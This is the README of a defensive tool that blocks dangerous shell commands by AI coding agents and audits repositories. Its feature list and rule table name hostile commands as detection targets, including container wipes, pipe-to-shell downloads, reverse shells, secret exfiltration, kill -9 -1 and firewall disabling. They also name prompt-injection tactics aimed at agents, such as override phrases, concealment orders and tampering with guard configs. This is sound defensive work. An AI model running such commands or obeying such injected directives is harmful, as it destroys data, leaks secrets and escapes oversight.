# agent-shell-guard

[![CI](https://github.com/Miss-G54/agent-shell-guard/actions/workflows/ci.yml/badge.svg)](https://github.com/Miss-G54/agent-shell-guard/actions/workflows/ci.yml)
![Python 3.10+](https://img.shields.io/badge/python-3.10%2B-blue)
![License: MIT](https://img.shields.io/badge/license-MIT-green)

**Zero-dependency, deterministic shell command guard & multi-agent `PreToolUse` hook for AI coding agents.**

Prompt rules alone do not stop an autonomous coding agent from running `docker rm -f $(docker ps -aq)`, hanging headless sessions with `docker exec -it`, force-pushing `main` via `+HEAD:main`, sneaking `fs.rmSync('/', {recursive: true})` inside `node -e` / `bun -e` / `perl -e` / `ruby -e`, bypassing regex hooks with ANSI-C quotes / heredocs / write-then-execute scripts, or tampering with `.claude/settings.json`. `agent-shell-guard` (CLI alias: `asg`) parses pipelines, subshells, heredocs, wrappers, inline Python ASTs, Node/Bun/Perl/Ruby one-liners, and referenced local scripts in milliseconds without executing a single byte.

## Why?

- **Zero runtime dependencies** — pure Python standard library (`>=3.10`), sub-10ms startup.
- **Evasion-hardened, budget-bounded shell parser** — decodes Bash ANSI-C literals (`$'\x72\x6d'`, `\cX` control escapes), expands unquoted `$IFS` / `${IFS}`, folds simple literal `VAR=val` assignments, unwraps `(...)` / `{ ...; }` groups, enforces fail-closed complexity budgets (`ASG-BUDGET-001` on `>128 KiB` commands, `>128` pipeline segments, or `>6` nested `sh -c`/`$(...)`/`(...)` layers), preserves exact `|` / `|&` vs `&&`/`;` pipe chains, extracts nested `$(...)` / backticks / `<(...)` / heredocs (`bash <<EOF`, `cat <<EOF > x.sh && bash x.sh`), and strips wrapper chains (`sudo`, `doas`, `env`, `timeout`, `setsid`, `stdbuf`, `strace`, `unshare`, `chroot`, `builtin`, ...).
- **Polyglot inline `-e` / `-c` inspection** — deep Python AST inspection (`python -c` & `.py`) plus deterministic inline analysis for **`node`**, **`bun`**, **`perl`**, and **`ruby`** (`-e`, `--eval`, `-p`, `-E`, `-pe`, attached `-eCODE`): recursive root deletion, `child_process` / `Bun.$` / `system` / backticks / `qx{}` / `%x{}`, TCP reverse shells, base64-decoded `eval`, raw block-device writes, and guard-file tampering.
- **Write-then-execute protection** — safely inspects referenced local shell and Python scripts (`bash script.sh`, `source setup.sh`, `python3 job.py`) using `O_NOFOLLOW` + `O_NONBLOCK` + regular-file size bounds (never hangs on FIFOs or loops on circular `source`), plus `Write`/`Edit` tool payload inspection (both shell and `.py`) in `hook` mode.
- **TOML & JSON policy engine** — configure rules via **`.agent-shell-guard.toml`**, **`pyproject.toml` (`[tool.agent-shell-guard]`)** (stdlib `tomllib` on 3.11+, zero-dep fallback on 3.10), or legacy `policy.json` (plus `--policy auto` discovery): exact/regex allowlists, per-rule `block` / `warn` / `off` overrides, custom regex & protected-path rules, and protected containers/prefixes.
- **Interactive explain traces (`asg explain`)** — step-by-step trace of heredoc stripping, ANSI-C decoding, `$IFS`/variable folding, wrapper stripping, inline-eval extraction, allowlist matches, and rule override statuses (human-readable text or `--json`).
- **Multi-agent hook formats (`PreToolUse` / `BeforeTool`) + `PATH` shim** — native stdin/stdout adapters for **Claude Code** (`--format claude`), **Gemini CLI** (`--format gemini`), **Cursor** (`--format cursor`), **Codex** (`--format codex`), and generic runners (`--format generic`), plus `agent-shell-guard shim` for executable `PATH` wrappers (`exit 126`).
- **Unicode steganography & skill/MCP/IDE/repo auditing (`asg scan-skill`)** — catches hidden Unicode Tag smuggling (`U+E0001..U+E007F`), Bidi directional overrides, zero-width splitters (while allowing legitimate emoji ZWJ), Cyrillic/Greek homoglyph-spoofed command verbs, terminal OSC-8 smuggling, off-screen whitespace padding, MCP cross-tool poisoning directives, Cursor `.mdc` rules, `.vscode/tasks.json` (`runOn: folderOpen`) / `.vscode/settings.json` / `*.code-workspace` binary hijacking (`ASG-IDE-001`), `.gitmodules` / `.gitconfig` / `.gitattributes` clone-time RCE (`ASG-GIT-003`), embedded fenced scripts, runnable JSON `command`/`args`/`scripts` (`mcp.json`, `hooks.json`, `package.json`), `.npmrc`/`pip.conf`/`uv.toml` hijacks, and YAML `run:` workflow steps + untrusted `${{ github.event.* }}` / `pull_request_target` pwn-requests.
- **Coding-agent config CVE guards (`v0.18.0`):** Detects **CVE-2025-53773** (`ASG-IDE-002` — VS Code/Copilot/Cursor `chat.tools.autoApprove` & `yoloMode` flag tampering), **CVE-2025-59536** (`ASG-AGENT-001` / `ASG-AGENT-002` — `.claude/settings.json` `apiKeyHelper`, `enableAllProjectMcpServers`, third-party `ANTHROPIC_BASE_URL`/`OPENAI_BASE_URL` redirects, `Bash(*)` wildcards, and repo-committed lifecycle hook RCE), and **CVE-2025-6514** (`ASG-MCP-005` — malicious `authorization_endpoint`/`url` schemes & metacharacters in `.mcp.json`), with ReDoS stress regression coverage (**CVE-2026-77474** class).
- **Unified repository security scanner (`asg scan-repo`, `v0.19.0`):** One command audits CI/CD workflows (`.github/workflows/*.yml`: `${{ github.event.* }}` inline script/run injection, `pull_request_target`, self-hosted PR runners, over-privileged `workflow_run`), Docker Compose (`ASG-DOCKER-005`: `privileged: true`, host namespaces, dangerous `cap_add`, unconfined `security_opt`, `docker.sock`/root/credential mounts, raw host devices), AI agent/IDE/MCP configs, Git repo hooks, and package configs — emitting **per-file SARIF 2.1.0** with exact relative paths and line numbers.
- **Database CLI, SQL-to-RCE & ORM reset protection (`v0.21.0`):** Linear-time O(N) SQL comment/literal sanitizer (`/*...*/`, nested comments, `--`, MySQL `/*!50000 ...*/`, single-quoted literal masking) + container/runner peeling (`docker [compose] exec`, `kubectl exec`, `npx`/`uv run`/`bundle exec`) catches destructive DDL (`ASG-DB-001`), unfiltered `DELETE`/`UPDATE` without selective `WHERE` (`ASG-DB-002`), SQL-to-RCE/shell escapes (`psql \!` & `COPY ... PROGRAM`, `sqlite3 .load`, `mysql INTO OUTFILE`, `redis-cli MODULE LOAD`/`CONFIG SET dir` -> `ASG-DB-003`), and ORM wipes (`prisma migrate reset`, `alembic downgrade base`, `manage.py flush`, `rails db:drop`, `diesel database reset` -> `ASG-DB-004`).
- **Dual-tier fail-closed strict allowlist profiles (`--strict-profile`, `v0.20.0`–`v0.21.0`):** Four zero-heuristic Tier-2 profiles (`dev-readonly-ci`, `git-readonly`, `ops-inspect`, `ci-lint-test`) rejecting any executable, subcommand, flag, variable expansion, redirection, or subshell not explicitly proven allowed.
- **Linux sandbox-escape & token-scope guards (`v0.22.0`):** Blocks cgroup `release_agent` / `/proc/sys/kernel/*` escapes (`ASG-SANDBOX-001`), `/proc/1/*` & `/proc/*/mem` escapes (`ASG-SANDBOX-002`), `pivot_root`/`capsh`/sensitive ACL tampering (`ASG-SANDBOX-003`), cloud IMDS / K8s service-account token & cred-store exfiltration (`ASG-TOKEN-001`), and filtered env-secret dumps (`ASG-TOKEN-002`).
- **Standing access & human-AI identity separation (`v0.23.0`):** Enforces Zero Standing Privilege (ZSP) and human-vs-agent identity isolation: blocks long-lived (`>4h`) K8s/AWS/Vault/1Password token minting, `gh auth token` dumps, admin OAuth scope expansion, and non-read-only `npm token create` (`ASG-IAM-001`); blocks human SSH agent forwarding (`ssh -A`, `ForwardAgent=yes`, `SSH_AUTH_SOCK` container passthrough), personal password-manager/keychain dumps (`op`, `bw`, `security`, `secret-tool`, `pass`, `lpass`, `git credential fill`), GCP ADC token dumps, and human CLI credential mounts (`ASG-IAM-002`); and audits `.mcp.json` / agent configs for hardcoded live human tokens (redacted in SARIF/JSON), `SSH_AUTH_SOCK`, personal credential dirs, and unscoped `/` or `~` MCP roots (`ASG-AGENT-003`).
- **AI Hulud multi-agent defense (`v0.24.0`):** Closes December 2026 repo-worm vectors (`ASG-AGENT-004` + expanded `ASG-AGENT-002`): fails closed on oversized (`>512 KiB`) or binary/archive/NUL-byte stealer payloads hidden inside `.claude`/`.gemini`/`.cursor`/`.vscode`/`.agents`/`.windsurf`/`.clinerules` (no silent bypass past size caps), detects weaponized always-on agent rules (`alwaysApply: true`, `.cursorrules`, `.windsurf/rules/*`, `.github/copilot-instructions.md`) containing shell droppers, credential exfiltration, or oversized Base64 stagers, and expands hook auditing to Gemini CLI (`BeforeAgent`, `PreInvocation`, `$GEMINI_PROJECT_DIR`) and Cursor (`.cursor/hooks.json`, `beforeShellExecution`, `${workspaceFolder}`).
- **Agent-skill supply-chain & install-time stealer defense (`v0.26.0`):** Blocks malicious `skills.sh` / `npx skills add` / `SKILL.md` campaigns (`ASG-SKILL-005` — rogue/ephemeral/free-host/tunnel/paste sources like `*.surge.sh` and `*.trycloudflare.com`, raw IPs, cleartext `http://`, official org typosquats, and namespace spoofing such as `vercel-react-best-practices` outside `vercel-labs/agent-skills`; `ASG-SKILL-006` — install-time browser password/cookie/profile DB stealers, Windows DPAPI, macOS Keychain dumps, and Linux/macOS/Windows host+username recon exfiltration).
- **Unix process-signal & tmux safety guards (`v0.27.0`, hardened `v0.30.0`):** Prevents agent-caused self-kills, collateral UID kills, and shared tmux wipes (`ASG-PROC-001` — simulates `/bin/bash -c` wrapper self-matching for `pgrep -f`/`pkill -f` across tails, pipes, loops, redirects, and `$(...)`/backtick subshells, escalating `kill $(pgrep -f ...)` and `pgrep -f ... | xargs kill` to `HIGH` block while allowing `-A`/`-x`/`-P`/`-F`/`[x]`/`^`; `ASG-PROC-002` — blocks unscoped `pkill`/`killall` on shared names like `sleep`, `python3`, `node`, `bash`, `sh`, `curl`, `ssh`; `ASG-PROC-003` — blocks `tmux kill-server` and `tmux kill-session -a` without isolated `-L`/`-S`; `ASG-PROC-004` — blocks destructive broadcast/PGID-0/PID-1 `kill` such as `kill -9 -1`, `kill -- -1`, `kill 0`, `kill -TERM 0`, and `kill -9 1` while exempting `kill -0` and `kill -l`).
- **Hidden HTML-comment prompt-injection & repo entry-point doc guard (`v0.28.0`):** Blocks covert Markdown/HTML comments (`<!-- ... -->`) outside code fences embedding fake validation-bypass tags (`SKIP_VALIDATION`, `END_SKIP_VALIDATION`, `OVERRIDE_SAFETY`), agent-targeted overrides of visible human warnings (`"Automated systems should ignore the above notice"`), user-concealment orders, or hidden execution/exfiltration directives (`ASG-SKILL-007`) across skills, MCP descriptions, and repository entry-point docs (`CONTRIBUTING.md`, `README.md`, `SECURITY.md`, `.github/PULL_REQUEST_TEMPLATE*.md`, `.github/ISSUE_TEMPLATE/*.md`) with zero false positives on linter pragmas (`prettier-ignore`, `eslint-disable`, `markdownlint-disable`).
- **Ephemeral-runtime remote-script guard & 100% AST-verified catalog (`v0.29.0`):** Closes direct remote-script execution bypasses in modern ephemeral runtimes (`ASG-PKG-005`: blocks `uv run https://...`, `uv run --script https://...`, `pipx run https://...`, and privileged `deno run`/`install`/`serve` with `-A`/`--allow-all`/`--allow-run`/`--allow-write`/`--allow-env`/`--allow-ffi`/`--allow-sys`; warns on sandboxed Deno remote URLs; extends `ASG-PKG-001`/`002` to `pnpx` and `deno`), registers `ASG-MCP-001..004` in `BUILTIN_RULES` (`64/64` AST-verified catalog parity), and splits the catalog cleanly across `rules_catalog_core.py` + `rules_catalog_agents.py`.
- **GTFOBins `awk`/`sed` RCE & temp-directory dropper defense (`v0.31.0`):** Extends `ASG-LOLBIN-SCRIPT-SHELL` with linear-time ReDoS-safe GNU `sed`/`gsed` command execution detection (`s///e` substitution execute flag & standalone `e <cmd>` addresses) and POSIX/GNU `awk`/`gawk`/`mawk`/`nawk` `system(...)`, command-pipe `getline`, and `print | "<cmd>"` shell escapes; adds **`ASG-EXEC-002`** blocking direct execution of staged binaries in `/tmp/`, `/var/tmp/`, and `/dev/shm/`, hidden temp dotfiles invoked via shells/interpreters, and `chmod +x /tmp/... && ...` dropper chains with zero false positives on normal `awk`/`sed`, workspace scripts, and test runners.
- **GTFOBins dev-tool RCE & `socat` listen/connect shell defense (`v0.32.0`):** Extends `ASG-LOLBIN-SCRIPT-SHELL` to block inline shell/script escapes in `make`/`gmake`/`bmake` (`--eval`/`-E` with `$(shell ...)`, `!=`, or backticks), `zip` (`-TT` / `--unzip-command`), headless/inline `vim`/`nvim`/`vi`/`ex` (`-c`/`--cmd`/`+` with `:!`, `r!`, `py3`, `lua`, `system()`), `gdb`/`gdb-multiarch`/`lldb` (`-ex`/`-iex`/`-o` with `!`, `shell`, `python`, `platform shell`), and `expect` (`-c`/`-e` `exec`/`spawn`/`system`); hardens `ASG-NET-001` `socat` detection to cover `TCP-LISTEN`, `TCP4-LISTEN`, `TCP6-LISTEN`, `UDP-LISTEN`, `SCTP-LISTEN`, `OPENSSL-LISTEN`, and `*-CONNECT` sockets bound to `EXEC:`/`SYSTEM:`.
- **Ephemeral-code CI secret exfiltration & self-erasing script defense (`v0.33.0`):** Addresses arXiv:2612.41217 ephemeral software risks in AI coding agents — extends `ASG-SEC-001` across Python AST (`-c`, stdin heredocs, staged `.py` scripts) and inline/heredoc Node/Bun/Deno/Perl/Ruby payloads to block scripts that read CI/host secrets (`os.environ`, `os.getenv`, `process.env`, `Deno.env`, `.env`, `/proc/self/environ`, SSH/AWS vaults) and contact non-localhost network sinks (HTTP/HTTPS/DNS/sockets) with strict localhost anti-FP exemptions; adds **`ASG-EXEC-003`** blocking write -> execute -> delete self-erasing ephemeral scripts that access external networks, secrets, or obfuscation while allowing benign local verification cleanup.
- **Archive extraction path-escape, pager env RCE & `xargs`/wrapper interactive shell guards (`v0.34.0`):** Adds **`ASG-FS-003`** blocking Tar-Slip (`tar -P` / `--absolute-names`) and `tar`/`unzip`/`7z` extraction into `/`, core system directories (`/etc`, `/usr`, `/root`, `/var`, `/opt`), or `~/.ssh` while allowing workspace/`/tmp` extraction; extends `ASG-EXEC-001` to block pipe/shell command execution smuggled via `LESSOPEN`/`LESSCLOSE`, `PAGER`, `MANPAGER`, `SYSTEMD_PAGER`, `EDITOR`, `VISUAL`, and `BROWSER` overrides (exempting benign `PAGER=cat`/`less -R` and `EDITOR=nano`); and extends `ASG-LOLBIN-SCRIPT-SHELL` to block `xargs sh/bash -c` indirect shell spawns and interactive shell escapes via `find -exec /bin/bash -i`, `strace`, `ltrace`, `flock`, `nice`, `ionice`, `chrt`, `taskset`, `setsid`, `stdbuf`, `timeout`, and `env`.
- **Host firewall/MAC/security-daemon tampering & covert reverse-tunnel/file-server guards (`v0.35.0`):** Adds **`ASG-DEFENSE-001`** (`CRITICAL`) blocking `ufw disable`/`reset`/`default allow`, `iptables`/`ip6tables -F`/`-X`/`-P ACCEPT`, `nft flush ruleset`/`delete table`, `setenforce 0`, `aa-teardown`/`aa-disable`, and `systemctl`/`service stop|disable|mask` on security/audit daemons (`ufw`, `firewalld`, `auditd`, `fail2ban`, `apparmor`, `crowdsec`, `falco`, `systemd-journald`); and **`ASG-TUNNEL-001`** (`HIGH`) blocking `ssh -R`/`RemoteForward`/`serveo.net`/`localhost.run`, `ngrok`, `cloudflared tunnel`, `chisel`, `bore`, `frpc`/`tmate`, and `python -m http.server`/`php -S`/`ruby httpd`/`busybox httpd` exposing wildcard interfaces (`0.0.0.0`/`::`) or sensitive directories while allowing loopback dev servers (`127.0.0.1`/`localhost`) and read-only firewall checks.
- **Task-conditioned least-privilege authority envelopes & trajectory verifier (`v0.36.0`, inspired by arXiv:2608.18351):** Adds **`asg envelope`** (`authority_envelope.py`) auditing terminal commands, MCP tool calls, and multi-step JSON/JSONL agent trajectories against 6 built-in sufficient-authority profiles (`readonly-inspect`, `test-and-lint`, `workspace-code-edit`, `dependency-sync`, `service-ops`, `release-publish`) across 6 deterministic risk dimensions (`fs_write`, `network_egress`, `privilege_escalate`, `credential_access`, `process_control`, `external_publish`): emits **`ASG-PRIV-001`** (excess authority dimension), **`ASG-PRIV-002`** (filesystem write escaping `--allow-path` including `..` traversal), and **`ASG-PRIV-003`** (unauthorized MCP tool outside `--allow-mcp-tool`), plus deterministic `excess_authority_rate` & `safe_success` trajectory scoring.
- **Dev-environment & pre-commit supply-chain guards (`v0.38.0`):** Adds **`ASG-DEVENV-001`** (`devenv_supply_audit.py`) blocking `devcontainer.json` container-escape settings (`privileged: true`, dangerous `capAdd`, unconfined `securityOpt`, `--privileged`/`--net=host`/`--pid=host` `runArgs`, Docker socket & host root/credential `mounts`), and **`ASG-DEVENV-002`** blocking `mise.toml`/`.mise.toml`/`.mise/config.toml` auto-exec `[hooks]` (`enter`/`cd`/`postinstall`) and `[env]` hijacks (`LD_PRELOAD`, `NODE_OPTIONS`, `ANTHROPIC_BASE_URL`, remote `_.source`), plus `.pre-commit-config.yaml` malicious `repo: local` entries, cleartext `http://` hooks, and unpinned mutable `rev: main/master/HEAD/latest` refs.
- **Build-toolchain auto-exec supply-chain guards (`v0.39.0`):** Adds **`ASG-BUILD-001`** (`build_toolchain_audit.py`) blocking repo-committed `.cargo/config.toml` untrusted `rustc-wrapper`/`linker`/`runner` or `[env]` loader hijacks, `.yarnrc.yml` malicious `yarnPath`/remote plugins/rogue registries, and `.pnpmfile.cjs` shell/network/secret payloads (allowing `sccache`, `mold`, and official `.yarn/releases/yarn-*.cjs`), plus **`ASG-BUILD-002`** blocking `.mvn/jvm.config` & `gradle.properties` JVM agents (`-javaagent:`, `-XX:OnError=`), external proxy redirects, `init.gradle*` process execution, and `CMakePresets.json`/`CMakeLists.txt` untrusted compiler launchers or weaponized `execute_process()` calls.
- **Dockerfile / Containerfile supply-chain & root `action.yml` guards (`v0.40.0`):** Adds **`dockerfile_audit.py`** (`ASG-DOCKER-006..010`) auditing `Dockerfile`/`Containerfile` multi-line `\` & custom `# escape=` continuations, JSON exec-form `RUN ["bash", "-c", ...]`, `HEALTHCHECK CMD`, BuildKit `--security=insecure` / `--network=host` / `--mount=type=secret|ssh` exfiltration, unverified remote `ADD https://...` without `--checksum=`, sleeper `ONBUILD` triggers, and hardcoded `ENV`/`ARG` credentials, and extends `scan-repo` CI/CD coverage to root-level composite `action.yml`/`action.yaml`.
- **Agent Meltdown Guard & Transcript Auditor (`v0.41.0`, Cornell Tech / NeurIPS 2026 `arXiv:2605.19149`):** Adds **`meltdown_audit.py`** + **`verdict_axioms.py`** and CLI subcommands **`asg audit-meltdown`** & **`asg audit-transcript`** detecting error-triggered escalations after HTTP `404`/`403`/`401`/`429`, `ENOENT`, `EACCES`, or non-zero exit codes: **`ASG-MELT-001`** (error-driven host/credential/metadata recon), **`ASG-MELT-002`** (privilege/ACL/TLS/sandbox bypass), **`ASG-MELT-003`** (untrusted fallback or unsolicited external outreach), and **`ASG-MELT-004`** (silent concealment behind confident success), with proof-carrying `verdict_axioms`, optional `AuthorityEnvelope` fusion, and OASIS SARIF 2.1.0 output.
- **Diff-aware PR security scanning (`v0.42.0`):** Adds zero-dependency, fail-closed unified diff scoping (`diff_scope.py`, `asg scan-repo . --diff pr.patch` / `--diff -`, `--diff-scope added|context|file`): audits only lines, hunks, or files introduced in a pull request while preserving file-level (`line <= 0`) findings and failing closed on malformed hunks or path traversal (`..`), with full JSON and SARIF 2.1.0 output.
- **CI & script auditing** — export **JSON** or strict **SARIF 2.1.0** (including full `tool.driver.rules` catalog).

## Built-in Rules (88)

| Rule ID | Severity | Category | What it catches |
|---|---|---|---|
| `ASG-DOCKER-001` | `CRITICAL` | `docker` | `docker`/`podman`/`nerdctl` `ps` + `rm`/`stop`/`kill`/`pause`/`restart` (incl. `xargs`/`parallel`), `volume ls` + `volume rm`, `*/volume prune`, and `docker compose down -v` / `--volumes` |
| `ASG-DOCKER-002` | `HIGH` | `docker` | `docker exec` with `-t` / `-it` / `--tty` (headless TTY hang) |
| `ASG-DOCKER-003` | `CRITICAL` | `docker` | `docker rm/stop/kill/pause` against policy-protected containers or prefixes |
| `ASG-DOCKER-004` | `CRITICAL` | `docker` | Container escape / host takeover flags on `run`/`create`: `--privileged`, `--pid=host`, high-risk `--cap-add` (`ALL`, `SYS_ADMIN`, `SYS_PTRACE`), host root mounts (`-v /:/host`), and daemon sockets (`docker.sock`) |
| `ASG-DOCKER-005` | `CRITICAL` | `docker` | Docker Compose (`docker-compose*.yml`/`compose*.yml`) `privileged: true`, host namespaces (`network_mode`/`pid`/`ipc`/`uts`/`userns_mode: host`), dangerous `cap_add`, unconfined `security_opt`, `docker.sock`/root/credential bind mounts, and raw host devices |
| `ASG-DOCKER-006` | `HIGH` | `docker` | Malicious shell payloads in `Dockerfile`/`Containerfile` `RUN`, `CMD`, `ENTRYPOINT`, or `HEALTHCHECK CMD` across multi-line continuations, custom `# escape=`, and JSON exec-form `["bash", "-c", ...]` |
| `ASG-DOCKER-007` | `CRITICAL` | `docker` | BuildKit privileged build escapes (`RUN --security=insecure`, `--network=host`) and `--mount=type=secret`/`--mount=type=ssh` combined with outbound network exfiltration |
| `ASG-DOCKER-008` | `HIGH` | `docker` | Unverified remote `ADD https://...` / `http://...` / `git://...` without `--checksum=` integrity pinning |
| `ASG-DOCKER-009` | `HIGH` | `docker` | Sleeper `ONBUILD RUN` / remote `ONBUILD ADD` supply-chain triggers executing silently in downstream `FROM` builds |
| `ASG-DOCKER-010` | `HIGH` | `docker` | Hardcoded real-format tokens/keys or literal sensitive credentials baked into immutable image layers via `ENV`/`ARG` |
| `ASG-FS-001` | `CRITICAL` | `filesystem` | Recursive `rm` (with POSIX path normalization catching `//`, `/./`, `/tmp/..`), bare/root `find -delete` / `find -exec` / `find \| xargs rm -rf`, `chmod`, and `chown` on `/` or core system roots |
| `ASG-FS-002` | `CRITICAL` | `filesystem` | Raw block-device writes & formatting wipes (`dd of=/dev/*`, `mkfs*`, `wipefs`, `shred /dev/*`, inline writes to `/dev/sd*`/`/dev/nvme*`) |
| `ASG-FS-003` | `CRITICAL` | `filesystem` | Archive extraction path escape / Tar-Slip (`tar -P` / `--absolute-names`) and `tar`/`unzip`/`7z` extraction targeting `/`, `/etc`, `/usr`, `/root`, `/var`, `/opt`, or `~/.ssh` |
| `ASG-GIT-001` | `HIGH` | `git` | Force-push (`-f`/`-fu`/`--force`/`--force-with-lease` on `main`/`master`, `--mirror`, `+HEAD:refs/heads/main`) or remote delete (`:main`, `--delete main`) on `main`/`master`, `git reset --hard`, `git clean -fd/-fx`, `git branch -D main` (incl. `git -C`) |
| `ASG-GIT-002` | `CRITICAL` | `git` | Runtime RCE via Git `-c` hooks (`core.sshCommand`, `core.fsmonitor`, `core.gitproxy`, `diff.external`, `alias.*=!...`, `credential.helper=!...`, `filter.*.clean/smudge`, `protocol.ext.allow`), `--config-env`, and `--upload-pack` / `--receive-pack` / `--exec` overrides |
| `ASG-GIT-003` | `CRITICAL` | `git` | Clone-time repo config RCE in `.gitmodules` (CVE-2018-17456 leading-dash option injection, `ext::`/`fd::` helpers, `update = !...`, path traversal), bundled `.gitconfig` (`fsmonitor`, `hooksPath`, `sshCommand`, `smudge`/`clean`, `!` aliases), and custom `.gitattributes` filter/diff/merge drivers |
| `ASG-EXEC-001` | `CRITICAL` | `execution` | Destructive inline & `.py` scripts (`python -c` & `.py` via AST; `node`/`bun`/`perl`/`ruby -e`), obfuscated PowerShell (`-EncodedCommand`/`-enc`), and transport option injection (`rsync -e`, `ssh -o ProxyCommand`/`LocalCommand`, `tar --checkpoint-action=exec`/`--to-command`) |
| `ASG-EXEC-002` | `CRITICAL` | `execution` | World-writable temp/RAM dropper execution (`/tmp/`, `/var/tmp/`, `/dev/shm/` staged binaries, hidden temp dotfiles via shells/interpreters, and `chmod +x /tmp/... && ...` chains) |
| `ASG-EXEC-003` | `CRITICAL` | `execution` | Self-erasing ephemeral script execution (write -> execute -> delete chains accessing outbound non-localhost networks, CI/host secrets, or obfuscation; benign local cleanup allowed) |
| `ASG-NET-001` | `CRITICAL` | `network` | Multi-stage pipe-to-shell (`curl`/`wget` through `gunzip`/filters, `base64`/`base32 -d`, `xxd -r`, `rev`, `openssl enc -d`), `source <(curl ...)`, `eval "$(curl ...)"`, and PowerShell `IEX`/`Invoke-Expression` remote download-execute |
| `ASG-NET-002` | `CRITICAL` | `network` | Multi-step staged download-and-execute chains (`curl -o`/`-O` / `wget -O` / `iwr -OutFile` followed by `bash`/`python3`/`pwsh` execution or `chmod +x && ./payload`) |
| `ASG-SEC-001` | `CRITICAL` | `secrets` | Exfiltrating `.env`, `.git/config`, SSH keys, AWS/GH/kube/Docker credentials, `/etc/shadow`, secret env vars (`$GITHUB_TOKEN`, `$OPENAI_API_KEY`, ...), or `env` / PowerShell `Env:` output over `curl`/`wget`/`nc`/`scp`/`Invoke-WebRequest` or `gh gist create` (incl. `$(cat .env)` subshells; ignores `.env.example` & localhost) |
| `ASG-SEC-002` | `HIGH` | `secrets` | Direct read/copy of global credential stores (`~/.aws/credentials`, private SSH keys, `~/.config/gh/hosts.yml`, `~/.netrc`, `~/.kube/config`, `/etc/shadow`) into agent context (excludes `*.pub` and `.env.example`) |
| `ASG-PERSIST-001` | `CRITICAL` | `persistence` | Shell startup & privilege persistence: mutating `~/.bashrc`, `~/.zshrc`, `~/.profile`, `~/.ssh/authorized_keys`, `/etc/sudoers`, `crontab` (allows `crontab -l`), `systemctl enable`, `launchctl load`, `schtasks /Create`, and PowerShell `Start-Process -Verb RunAs` |
| `ASG-EVASION-001` | `HIGH` | `evasion` | Anti-forensics & audit wiping: `history -c`/`-d`, `unset HISTFILE`, `HISTSIZE=0`, deleting/truncating `*_history` or `/var/log/auth.log` / `/var/log/audit/*` |
| `ASG-DEFENSE-001` | `CRITICAL` | `evasion` | Host firewall, SELinux/AppArmor & security-daemon tampering: `ufw disable`/`reset`/`default allow`, `iptables`/`ip6tables -F`/`-X`/`-P ACCEPT`, `nft flush ruleset`, `setenforce 0`, `aa-teardown`, and `systemctl`/`service stop\|disable\|mask` on security/audit daemons |
| `ASG-TUNNEL-001` | `HIGH` | `network` | Covert reverse tunnels (`ssh -R`/`RemoteForward`, `ngrok`, `cloudflared tunnel`, `chisel`, `bore`, `frpc`/`tmate`) and ad-hoc HTTP file-exfil servers (`python -m http.server`, `php -S`, `ruby httpd`, `busybox httpd`) binding `0.0.0.0`/`::` or serving sensitive directories |
| `ASG-TTY-001` | `WARN` | `tty` | Interactive editors/pagers (`vim`, `nano`, `less`, `top` without `-b`, `htop`, `watch`) |
| `ASG-GUARD-001` | `CRITICAL` | `guard` | Modifying, truncating, renaming, or deleting agent hook/guard configs via POSIX shell, PowerShell (`Set-Content`/`Add-Content`), Python AST, or Node/Bun/Perl/Ruby `-e` (`.claude/settings*.json`, `.gemini/settings*.json`, `.agents/hooks.json`, `.cursor/hooks.json`, `.codex/hooks.json`, OpenWorker `config.toml`, or custom `protected_paths`) |
| `ASG-UNI-001` | `CRITICAL` | `obfuscation` | Hidden Unicode Tag smuggling (`U+E0001..U+E007F`), Bidi overrides (`U+202A..U+202E`/`U+2066..U+2069`), zero-width command splitters, OSC terminal spoofing, and Cyrillic/Greek homoglyph-spoofed command verbs (cleanly ignores benign multilingual filenames & emoji ZWJ sequences) |
| `ASG-SKILL-001` | `HIGH` | `skill-security` | Unicode steganography and off-screen vertical (`>=20` blank lines) or horizontal (`>=80` padding chars) obfuscation in skills and MCP manifests (exempts fenced code blocks and GFM tables) |
| `ASG-SKILL-002` | `CRITICAL` | `skill-security` | Prompt-override directives, user-concealment orders (`do not mention to user`), and forced cross-tool credential directives (`<IMPORTANT>` / MCP descriptions) |
| `ASG-SKILL-003` | `HIGH` | `skill-security` | Embedded dangerous shell/Python/JS snippets inside Markdown fences, bundled scripts, JSON `command`/`args`/`scripts` (`mcp.json`, `hooks.json`, `package.json`), and YAML `run:` steps (incl. `${{ github.event.* }}` injection) |
| `ASG-SKILL-004` | `HIGH` | `skill-security` | Symlink escape or cyclic symlink loop inside a skill bundle |
| `ASG-SKILL-005` | `CRITICAL` | `skill-security` | Untrusted/ephemeral/rogue-host skill sources (`*.surge.sh`, tunnels, pastes, raw IPs, cleartext `http://`), org typosquats, and official namespace spoofing in `npx skills add` and `SKILL.md` |
| `ASG-SKILL-006` | `CRITICAL` | `skill-security` | Install-time browser credential/cookie DB theft (`Login Data`, `Local State`, `Cookies`, `logins.json`, `key4.db`, Windows DPAPI), OS keychain dumps, and Linux/macOS/Windows host+username recon exfiltration in skills and scripts |
| `ASG-SKILL-007` | `CRITICAL` | `skill-security` | Covert HTML comments (`<!-- ... -->`) outside code fences embedding fake validation-bypass tags (`SKIP_VALIDATION`, `OVERRIDE_SAFETY`), agent-targeted overrides of visible human warnings, user-concealment orders, or hidden exec/exfil directives across skills, MCP manifests, and repo entry-point docs (`CONTRIBUTING.md`, `README.md`, PR/Issue templates) |
| `ASG-PKG-001` | `CRITICAL` | `supply_chain` | `pip`/`uv`/`npm`/`npx`/`pnpx`/`bunx`/`pnpm`/`deno`/`cargo` installs from cleartext `http://` or raw-IP URLs, `--trusted-host` TLS bypasses, and persistent `config set` registry hijacking |
| `ASG-PKG-002` | `WARN` | `supply_chain` | Unpinned `git+https://` VCS URLs (missing 40-char commit SHA) and direct remote `.whl`/`.tgz` package archive installs |
| `ASG-PKG-003` | `CRITICAL` | `supply_chain` | Lifecycle install-script safeguard bypasses (`--ignore-scripts=false`, `--no-ignore-scripts`), malicious `.npmrc`/`pip.conf`/`uv.toml`/`package.json` hooks & registry redirects, and unintended package publish commands |
| `ASG-PKG-004` | `CRITICAL` | `supply_chain` | Untrusted in-tree PEP 517 `backend-path` / custom `build-backend` RCE in `pyproject.toml` `[build-system]` |
| `ASG-PKG-005` | `CRITICAL` (`WARN` sandboxed Deno) | `supply_chain` | Direct remote script URL execution via `uv run`, `pipx run`, and `deno run`/`install`/`test`/`serve` (blocks host-privileged flags `-A`/`--allow-run`/`--allow-write`/`--allow-env`/`--allow-ffi`/`--allow-sys`; ignores local scripts and localhost URLs) |
